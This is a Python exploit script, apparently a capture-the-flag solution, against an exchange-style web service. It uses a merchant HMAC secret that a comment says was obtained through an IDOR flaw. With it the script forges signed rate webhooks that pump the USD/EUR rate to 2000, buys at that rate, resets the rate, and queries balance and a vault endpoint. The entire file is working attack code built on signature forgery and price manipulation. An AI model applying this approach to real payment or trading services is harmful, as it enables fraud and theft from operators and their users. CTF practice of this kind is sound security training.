import hmac, hashlib, json, time, sys, urllib.request
H = "https://triangular.ctf.schlisa.org"
S = open("session.txt").read().strip()
SECRET = b"mk_b41d7e2f9a0c43d8b6e5f1a2c3d4e5f6"  # merchant 2 (rate_publisher, USD/EUR) via kit IDOR

def req(method, path, body=None, extra=None):
    time.sleep(0.5)
    data = None
    hdr = {"X-Session": S}
    if body is not None:
        data = json.dumps(body).encode(); hdr["Content-Type"] = "application/json"
    if extra: hdr.update(extra)
    r = urllib.request.Request(H + path, data=data, headers=hdr, method=method)
    try:
        with urllib.request.urlopen(r, timeout=15) as f: out = f.read().decode()
    except urllib.error.HTTPError as e: out = f"HTTP {e.code} " + e.read().decode()
    print(method, path, body or "", "->", out); return out

def canon(b): return json.dumps(b, sort_keys=True, separators=(",", ":"))

# sanity: reproduce test vector
tv = {"merchant_id":1,"pair":"USD/EUR","rate":0.92,"ts":1700000000}
assert hmac.new(b"demo-secret-for-test-vector", canon(tv).encode(), hashlib.sha256).hexdigest() == "fe1cd6642a8c62eb6fe4355e7c2d12d2a12be7683fb414eef4ebfcde7f13538b"

def publish(rate, ts):
    b = {"merchant_id":2,"pair":"USD/EUR","rate":rate,"ts":ts}
    sig = hmac.new(SECRET, canon(b).encode(), hashlib.sha256).hexdigest()
    return req("POST", "/webhook/rates", b, {"X-Signature": sig})

step = sys.argv[1]
if step == "pump":   publish(2000.0, int(time.time()))
if step == "reset":  publish(0.92, int(time.time()))
if step == "buy":    req("POST", "/trade", {"from":"USD","to":"EUR","amount":1000})
if step == "rates":  req("GET", "/rates")
if step == "bal":    req("GET", "/balance")
if step == "vault":  req("GET", "/vault")
